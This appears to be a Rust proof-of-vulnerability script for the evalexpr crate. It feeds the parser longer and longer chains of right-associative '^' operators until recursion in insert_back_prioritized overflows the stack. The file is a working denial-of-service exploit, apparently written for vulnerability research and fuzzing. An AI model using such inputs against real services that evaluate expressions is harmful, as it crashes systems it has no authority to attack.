// PoV: evalexpr / pow — right-assoc chain `2^2^ … ^2` — insert_back_prioritized walks the right spine
// Amplifier: right-assoc chain `2^2^ … ^2` — insert_back_prioritized walks the right spine
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-02-pow        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    // "2^2^...^2" with n '^' operators -> n+1 operands, right-associative chain.
    let mut s = String::with_capacity(2 * n + 1);
    s.push('2');
    for _ in 0..n {
        s.push_str("^2");
    }
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let Ok(text) = std::str::from_utf8(data) else {
        return Err("not utf-8".to_string());
    };
    match evalexpr::build_operator_tree::<evalexpr::DefaultNumericTypes>(text) {
        Err(e) => Err(format!("{e:?}")),
        Ok(node) => match node.eval() {
            Ok(_v) => Ok(()),
            Err(e) => Err(format!("{e:?}")),
        },
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
